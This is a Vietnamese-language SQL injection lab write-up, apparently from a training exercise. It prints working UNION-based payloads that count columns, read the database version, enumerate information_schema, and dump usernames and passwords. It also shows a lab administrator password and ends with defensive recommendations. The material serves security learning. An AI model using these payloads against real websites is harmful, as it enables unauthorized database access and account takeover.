# Write-up-SQL-injection
# 🔒 SQL Injection Write-up

<div align="center">

![SQL Injection](https://img.shields.io/badge/SQL-Injection-red?style=for-the-badge&logo=mysql&logoColor=white)
![Security](https://img.shields.io/badge/Security-Penetration%20Testing-orange?style=for-the-badge&logo=shield&logoColor=white)
![Database](https://img.shields.io/badge/Database-MySQL-blue?style=for-the-badge&logo=mysql&logoColor=white)

</div>

---

## 📋 Câu 4: SQL Injection - Liệt kê thông tin cơ sở dữ liệu

### 🎯 Mục tiêu
Khai thác lỗ hổng SQL injection để liệt kê nội dung cơ sở dữ liệu và lấy thông tin phiên bản database.

### 🔍 Quá trình thực hiện

#### 🔸 Bước 1: Kiểm tra giao diện và xác định lỗ hổng
- ✅ Truy cập vào trang web và kiểm tra các điểm có thể bị tấn công SQL injection
- ✅ Xác định các form input hoặc parameter có thể bị khai thác

#### 🔸 Bước 2: Xác định số cột trong truy vấn
> **💡 Payload sử dụng:**
```sql
'+UNION+SELECT+'abc','def'--
```

> **📊 Kết quả:**
- ✅ Xuất hiện 2 dòng với nội dung "abc" và "def"
- ✅ Chứng minh truy vấn gốc có đúng 2 cột
- ✅ Xác nhận có thể sử dụng UNION SELECT để khai thác

#### 🔸 Bước 3: Lấy thông tin phiên bản database
> **💡 Payload sử dụng:**
```sql
'+UNION+SELECT+@@version,+NULL#
```

> **📊 Kết quả:**
- ✅ Hiển thị phiên bản của cơ sở dữ liệu
- ✅ Xác nhận thành công việc khai thác SQL injection

### 🎯 Kết luận
> ⚠️ **Cảnh báo:** Đã thành công khai thác lỗ hổng SQL injection để lấy thông tin phiên bản cơ sở dữ liệu, chứng minh hệ thống có lỗ hổng bảo mật nghiêm trọng.

---

## 🔐 Câu 5: SQL Injection - Đăng nhập với tài khoản Administrator

### 🎯 Mục tiêu
Khai thác SQL injection để lấy thông tin tài khoản administrator và thực hiện đăng nhập trái phép.

### 🔍 Quá trình thực hiện

#### 🔸 Bước 1: Liệt kê tất cả các bảng trong database
> **💡 Payload sử dụng:**
```sql
'+UNION+SELECT+table_name,+NULL+FROM+information_schema.tables--
```

> **📊 Kết quả:**
- ✅ Lấy được danh sách tất cả các bảng trong database
- ✅ Xác định các bảng có khả năng chứa thông tin người dùng

#### 🔸 Bước 2: Xác định bảng chứa thông tin người dùng
- 🔍 Phân tích danh sách bảng đã lấy được
- 🎯 Xác định bảng `users_ifhciw` có khả năng cao nhất chứa thông tin người dùng

#### 🔸 Bước 3: Liệt kê các cột trong bảng users
> **💡 Payload sử dụng:**
```sql
'+UNION+SELECT+column_name,+NULL+FROM+information_schema.columns+WHERE+table_name='users_ifhciw'--
```

> **📊 Kết quả:**
- ✅ Lấy được các trường: `password_pphepo`, `email`, `username_aaxkto`
- ✅ Xác định cấu trúc bảng chứa thông tin đăng nhập

#### 🔸 Bước 4: Lấy thông tin tài khoản
> **💡 Payload sử dụng:**
```sql
'+UNION+SELECT+username_aaxkto,+password_pphepo+FROM+users_ifhciw--
```

> **📊 Kết quả:**
- ✅ Lấy được bảng chứa các tài khoản và mật khẩu
- ✅ Tìm thấy tài khoản administrator

### 🚨 Thông tin tài khoản bị lộ
```bash
┌───────────────┬─────────────────────────┐
│ Username      │ Password                │
├───────────────┼─────────────────────────┤
│ Administrator │ Gfr2yx3szz63wprrvxig   │
└───────────────┴─────────────────────────┘
```

#### 🔸 Bước 5: Thực hiện đăng nhập
- 🔑 Sử dụng thông tin tài khoản đã lấy được
- ✅ Thực hiện đăng nhập thành công với quyền administrator

### 🎯 Kết luận
> ⚠️ **Cảnh báo nghiêm trọng:** Đã thành công khai thác lỗ hổng SQL injection để:

1. 📊 **Liệt kê cấu trúc database**
2. 🔓 **Lấy thông tin tài khoản administrator**
3. 🚪 **Thực hiện đăng nhập trái phép với quyền cao nhất**

> 💥 **Tác động:** Điều này cho thấy hệ thống có lỗ hổng bảo mật nghiêm trọng, cho phép kẻ tấn công có thể:
- 🗄️ Truy cập toàn bộ dữ liệu trong database
- 👤 Lấy thông tin nhạy cảm của người dùng
- 👑 Thực hiện các hành động với quyền administrator

---

## 📝 Câu 9: [Đang cập nhật...]

### 🎯 Mục tiêu
> ⏳ **[Chưa hoàn thành]**

### 🔍 Quá trình thực hiện
> ⏳ **[Chưa hoàn thành]**

### 🎯 Kết luận
> ⏳ **[Chưa hoàn thành]**

---

## 📊 Tổng kết và Khuyến nghị

### 🚨 Các lỗ hổng được phát hiện

| Lỗ hổng | Mức độ | Mô tả |
|---------|--------|-------|
| 🔴 **SQL Injection** | **Nghiêm trọng** | Hệ thống không có cơ chế bảo vệ chống SQL injection |
| 🟡 **Thiếu Input Validation** | **Trung bình** | Không kiểm tra và làm sạch dữ liệu đầu vào |
| 🔴 **Thông tin nhạy cảm** | **Nghiêm trọng** | Mật khẩu được lưu trữ dưới dạng plain text |

### 🛡️ Khuyến nghị bảo mật

#### 🔧 Biện pháp kỹ thuật
- ✅ **Sử dụng Prepared Statements**: Thay thế string concatenation bằng prepared statements
- ✅ **Input Validation**: Kiểm tra và làm sạch tất cả dữ liệu đầu vào
- ✅ **Mã hóa mật khẩu**: Sử dụng hash functions như bcrypt để mã hóa mật khẩu
- ✅ **Principle of Least Privilege**: Giới hạn quyền truy cập database
- ✅ **Error Handling**: Không hiển thị thông tin lỗi chi tiết cho người dùng
- ✅ **Web Application Firewall**: Triển khai WAF để phát hiện và chặn các cuộc tấn công SQL injection

#### 📋 Checklist bảo mật
- [ ] Kiểm tra tất cả input parameters
- [ ] Implement parameterized queries
- [ ] Mã hóa tất cả mật khẩu
- [ ] Giới hạn quyền database user
- [ ] Cấu hình error handling
- [ ] Triển khai WAF
- [ ] Thực hiện penetration testing định kỳ

---

<div align="center">

### 🎓 **Kết luận**

> 💡 **Bài học:** SQL injection là một trong những lỗ hổng bảo mật phổ biến và nguy hiểm nhất trong web application. Việc hiểu rõ cách thức tấn công và phòng chống là vô cùng quan trọng đối với các developer và security professional.

**📅 Ngày thực hiện:** `[Ngày hiện tại]`  
**👨‍💻 Tác giả:** `[Tên của bạn]`  
**🏷️ Tags:** `#SQLInjection` `#WebSecurity` `#PenetrationTesting` `#DatabaseSecurity`

</div>
